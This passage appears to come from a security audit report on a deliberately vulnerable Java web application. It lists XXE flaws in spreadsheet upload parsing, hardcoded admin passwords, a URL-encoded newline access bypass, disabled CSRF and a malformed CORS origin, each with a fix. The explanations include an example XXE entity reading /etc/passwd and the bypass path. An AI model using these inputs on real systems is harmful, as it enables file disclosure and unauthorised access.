- **Explanation**: XMLBeam projection of an XML request body is vulnerable to CVE-2018-1259 when a vulnerable xmlbeam version is used; external entities in the payload are resolved, allowing file disclosure/SSRF.

## src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java

### [HIGH] XXE via malicious XLSX upload (Apache POI OOXML parsing)
- **File**: `src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java:46`
- **CWE**: CWE-611
- **Evidence**:
```
XSSFWorkbook wb = new XSSFWorkbook(file.getInputStream()); // xxe vuln
```
- **Explanation**: The endpoint parses an attacker-supplied XLSX file directly with `XSSFWorkbook`. With poi-ooxml ≤ 3.10, the internal XML parser (e.g., for `[Content_Types].xml`) does not disable external entities, so an attacker uploads a crafted xlsx containing an external entity DTD to read local files (`file:///etc/passwd`) or perform SSRF/internal port scanning. The response returns parsed cell contents, enabling out-of-band or in-band exfiltration of file contents. Fix: upgrade poi-ooxml to ≥ 3.15 (also mitigates the related DoS in ≤ 3.14) or disable external entity resolution on the underlying parser.

## src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java

### [HIGH] XXE via malicious xlsx file parsed by xlsx-streamer
- **File**: `src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java:36`
- **CWE**: CWE-611
- **Evidence**:
```
StreamingReader.builder().open(file.getInputStream());
```
- **Explanation**: The endpoint accepts an attacker-supplied xlsx file and parses it with com.monitorjbl.xlsx StreamingReader. Versions below 2.1.0 of xlsx-streamer do not disable external entity resolution when unzipping/parsing the embedded XML (e.g. `xl/workbook.xml`). An attacker uploads a crafted xlsx containing an XML entity (e.g. `<!ENTITY xxe SYSTEM "file:///etc/passwd">` or an HTTP entity) and the parser resolves it, allowing local file read, SSRF to internal services, and potential DoS via billion laughs. Fix: upgrade xlsx-streamer to 2.1.0+ or disable DTDs/external entities in the underlying SAX parser.

## src/main/java/org/joychou/security/WebSecurityConfig.java

### [HIGH] Hardcoded in-memory credentials
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:113-114`
- **CWE**: CWE-798
- **Evidence**:
```java
.withUser("joychou").password("joychou123").roles("USER").and()
.withUser("admin").password("admin123").roles("USER", "ADMIN");
```
- **Explanation**: Plaintext passwords are hardcoded in source. Anyone with access to the code (or the compiled artifact) obtains valid admin credentials, and the passwords can never be rotated without a redeployment. Passwords should be externalized and stored as bcrypt hashes from configuration/environment.

### [HIGH] Regex-based access rule bypassable via URL-encoded newline (CVE-2022-22978 pattern)
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:79`
- **CWE**: CWE-863
- **Evidence**:
```java
.regexMatchers("/black_path.*").denyAll()    // 如果正则匹配到/black_path，则forbidden
```
- **Explanation**: `regexMatchers` matches against the request URI, and `.` in Java regex does not match `\n`. Spring Security (affected versions before the CVE-2022-22978 fix) decodes `%0a` in the path, so a request to `/black_path%0a` fails the regex but still routes to the `/black_path` controller, bypassing the `denyAll()` restriction. Use `antMatchers("/black_path/**")` or a fixed-up regex (`/black_path(.*)` with `DOTALL`, or better `mvcMatchers`).

### [MEDIUM] CSRF protection disabled by default
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:31-32,53-55`
- **CWE**: CWE-352
- **Evidence**:
```java
@Value("${joychou.security.csrf.enabled}")
private Boolean csrfEnabled = false;
...
if (!csrfEnabled) {
    return false;
}
```
- **Explanation**: The matcher returns `false` (no CSRF check) whenever `joychou.security.csrf.enabled` is not explicitly set to `true` in configuration. A missing or misconfigured property silently disables CSRF protection for all state-changing requests, allowing cross-site requests to forge authenticated actions (combined with `setAllowCredentials(true)` CORS and remember-me sessions). Fail-safe behavior should default to enabled.

### [LOW] Invalid CORS origin entry silently weakens origin whitelist
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:97`
- **CWE**: CWE-942
- **Evidence**:
```java
allowOrigins.add("joychou.org");
```
- **Explanation**: `CorsConfiguration.setAllowedOrigins` requires origins with a scheme (e.g. `https://joychou.org`); a bare domain is never matched, so the intended origin is not actually allowed — or, depending on downstream origin-checking code that may treat it loosely, it can lead to permissive origin handling. Combined with `setAllowCredentials(true)` (line 102), any relaxation of origin matching would allow authenticated cross-origin requests from attacker-controlled sites. Origins should be specified as full `scheme://host` values.

## src/main/resources/logback-online.xml

_No vulnerabilities found._
